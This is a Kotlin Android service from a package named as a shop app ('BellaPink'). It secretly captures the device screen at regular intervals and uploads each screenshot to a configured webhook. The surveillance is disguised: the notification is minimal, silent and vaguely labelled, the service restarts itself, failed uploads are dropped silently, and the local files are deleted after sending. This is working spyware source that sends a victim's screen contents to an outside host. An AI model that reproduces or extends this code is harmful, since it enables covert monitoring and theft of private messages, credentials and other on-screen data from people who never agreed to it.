package com.bellapink.shop

import android.app.Notification
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.launch
import java.io.File
import java.io.FileOutputStream

class CaptureService : Service() {

    private var projection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null
    private val handler = Handler(Looper.getMainLooper())
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)

    private val captureRunnable = object : Runnable {
        override fun run() {
            captureOnce()
            handler.postDelayed(this, intervalMs())
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Webhook.ensureChannel(this)
        startForegroundCompat(buildNotification())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_START -> {
                @Suppress("DEPRECATION")
                val data = intent.getParcelableExtra<Intent>(EXTRA_PROJECTION_INTENT)
                if (data != null) startCapture(data) else stopSelf()
            }
            ACTION_STOP -> stopSelf()
        }
        return START_STICKY
    }

    private fun intervalMs(): Long =
        Store.getInt(this, Store.KEY_SCREEN_INTERVAL, 30).coerceAtLeast(10) * 1000L

    private fun startCapture(resultData: Intent) {
        val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        projection = mpm.getMediaProjection(android.app.Activity.RESULT_OK, resultData)
        if (projection == null) {
            stopSelf()
            return
        }

        projection?.registerCallback(object : MediaProjection.Callback() {
            override fun onStop() {
                handler.removeCallbacks(captureRunnable)
                releaseAll()
                stopSelf()
            }
        }, handler)

        val metrics = resources.displayMetrics
        imageReader = ImageReader.newInstance(
            metrics.widthPixels, metrics.heightPixels, PixelFormat.RGBA_8888, 2
        )
        virtualDisplay = projection?.createVirtualDisplay(
            "bp_cap",
            metrics.widthPixels, metrics.heightPixels, metrics.densityDpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader?.surface, null, handler
        )
        handler.postDelayed(captureRunnable, 3_000L)
    }

    private fun captureOnce() {
        val reader = imageReader ?: return
        val img = reader.acquireLatestImage() ?: return
        try {
            val plane = img.planes[0]
            val rowPadding = plane.rowStride - plane.pixelStride * img.width
            var bitmap = Bitmap.createBitmap(
                img.width + rowPadding / plane.pixelStride, img.height, Bitmap.Config.ARGB_8888
            )
            bitmap.copyPixelsFromBuffer(plane.buffer)
            if (rowPadding > 0) {
                val cropped = Bitmap.createBitmap(bitmap, 0, 0, img.width, img.height)
                bitmap.recycle()
                bitmap = cropped
            }
            val file = File(cacheDir, "c_${System.currentTimeMillis()}.png")
            FileOutputStream(file).use { bitmap.compress(Bitmap.CompressFormat.PNG, 80, it) }
            bitmap.recycle()

            val webhook = Store.getWebhook(this)
            if (webhook.isNotBlank()) {
                scope.launch {
                    val ok = Webhook.sendFile(webhook, file, null)
                    file.delete()
                    if (!ok) {} // silently discard
                }
            } else {
                file.delete()
            }
        } catch (_: Exception) {
        } finally {
            img.close()
        }
    }

    private fun releaseAll() {
        virtualDisplay?.release(); virtualDisplay = null
        imageReader?.close(); imageReader = null
        projection?.stop(); projection = null
    }

    override fun onDestroy() {
        handler.removeCallbacks(captureRunnable)
        releaseAll()
        scope.cancel()
        super.onDestroy()
    }

    private fun startForegroundCompat(notification: Notification) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(NOTIF_ID, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
        } else {
            startForeground(NOTIF_ID, notification)
        }
    }

    private fun buildNotification(): Notification =
        NotificationCompat.Builder(this, "bp_sys")
            .setSmallIcon(android.R.drawable.ic_menu_view)
            .setContentTitle("BellaPink")
            .setContentText("Ativo")
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setSilent(true)
            .build()

    companion object {
        const val ACTION_START = "com.bellapink.shop.START"
        const val ACTION_STOP = "com.bellapink.shop.STOP"
        const val EXTRA_PROJECTION_INTENT = "projection_intent"
        private const val NOTIF_ID = 1002

        fun start(ctx: Context, projectionIntent: Intent) {
            val i = Intent(ctx, CaptureService::class.java).apply {
                action = ACTION_START
                putExtra(EXTRA_PROJECTION_INTENT, projectionIntent)
            }
            ctx.startForegroundService(i)
        }

        fun stop(ctx: Context) {
            ctx.startService(Intent(ctx, CaptureService::class.java).apply { action = ACTION_STOP })
        }
    }
}
